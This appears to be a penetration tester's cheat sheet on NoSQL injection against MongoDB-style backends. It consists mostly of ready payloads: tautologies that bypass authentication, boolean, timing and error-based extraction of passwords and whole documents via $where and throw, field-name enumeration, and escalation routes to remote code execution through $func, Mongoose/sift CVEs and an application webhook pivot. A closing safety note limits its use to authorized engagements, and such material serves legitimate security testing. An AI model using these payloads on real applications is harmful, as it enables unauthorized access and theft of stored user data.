# Syntax injection and server-side JavaScript ($where/$function/$func)

Distilled from notes 01, 05, 06, 10, 12, 14, 16. Paraphrased. The "break the query / run JS" class.

## Syntax breakout (string-concatenated queries)
`query = { $where: `this.username == '${username}'` }` or a filter built by string concat.
- **Tautology:** `admin' || 'a'=='a`, `' || 1==1//`, `' || 1==1%00`, `fizzy'||'1'=='1`.
- **Kill trailing conditions:** truthy + comment/null-byte - `' || 1 || 'x`, `' || 1%00`. Null-byte on a value: `fizzy'%00` (MongoDB may ignore chars after `\u0000`, dropping e.g. `&& this.released==1`).
- **Add your own `$where`** when you only control a value in a JSON filter: inject `","username":{"$ne":""},"$where":"<js>` so the filter becomes `{"username":"","username":{"$ne":""},"$where":"<js>"}` (duplicate-key redefines username to match all; last-key-wins on permissive parsers).

## $where JavaScript execution
If input reaches `$where`, `$function`, `$accumulator`, or `mapReduce`, the engine runs server-side JS.
- **Confirm:** `{"$where":"0"}` vs `{"$where":"1"}` (different = evaluated); `{"$where":"1==1"}`.
- **Boolean exfil:** `admin' && this.password[0] == 'a' || 'a'=='b` (true iff 1st char is 'a'); `this.password.match(/\d/)` (has a digit?).
- **Field identify:** `admin' && this.password!=''` vs `admin' && this.foo!=''` - identical to the known-field response = field exists.
- **Field enumeration:** `{"$where":"Object.keys(this)[0].match('^.{0}a.*')"}` - 1st char of the 1st field name; iterate index+char to recover unknown field names.

NOTE: server-side JS is DEPRECATED since MongoDB 8.0; `security.javascriptEnabled` (default true mid-2026) can disable it; `$expr` does not run JS and is not vulnerable. Treat `$where` JS as a LEGACY avenue to test, not assume - fall back to `$regex` operator extraction.

## Timing-based (when no visible/error channel)
- `{"$where":"sleep(5000)"}` - 5s delay on successful injection (note: `sleep` isn't exposed by default in the modern JS sandbox).
- Portable CPU busy-loop: `{"$where":"var d=new Date();do{var c=new Date();}while(c-d<5000);return true;"}`.
- Conditional: `admin'+function(x){if(x.password[0]==="a"){sleep(5000)};}(this)+'` (delay iff char matches).

## Error-based (fast full-document exfil, SensePost - note 16)
Prereq: the app leaks the NoSQL server's error messages. `throw` surfaces the `this` document:
```
throw new Error(JSON.stringify(this))                 # dumps the first full document, incl. unknown fields
```
- Into an existing `$where`: `'; throw new Error(JSON.stringify(this));'` (escape + `;` + throw + `;` + fix quote; or null-byte after).
- Paginate to later docs: `if(this._id>'<last_id>'){throw new Error(JSON.stringify(this))}` (bump `_id` each round).
- Without `$where` (works even when JS is disabled): `"$expr":{"$toInt":["$username"]}` (cast error reveals the value); or `$expr:{$function:{body:function(u){throw new Error(u);},args:["$username"],lang:"js"}}`.
Error-based is NoSQLi's analogue to error-based SQLi (NoSQLi has no UNION, except inside an aggregate pipeline).

## Escalation to RCE
- **`$func`** (MongoLite / Cockpit CMS): `"user":{"$func":"var_dump"}` -> arbitrary function execution.
- **`$lookup`** (aggregate only) reads another collection: `[{"$lookup":{"from":"users","pipeline":[{"$match":{"password":{"$regex":"^.*"}}}]}}]`.
- **Mongoose `populate.match` / sift** (CVE-2024-53900/CVE-2025-23061): a `$where` value reaches the in-process `sift` library -> JS executes on the NODE app server = RCE (see engines ref).
- **App-feature pivot:** auth-bypass -> admin -> a feature that runs server-side scripts (Rocket.Chat incoming webhook script -> RCE, note 14).

## Safety
Every `$where`/always-true payload can alter or destroy data if the value is reused in an UPDATE/DELETE. Keep PoCs read-only and minimal; error-based dumps real documents - extract a minimal proof, not the whole collection, outside an authorized engagement.
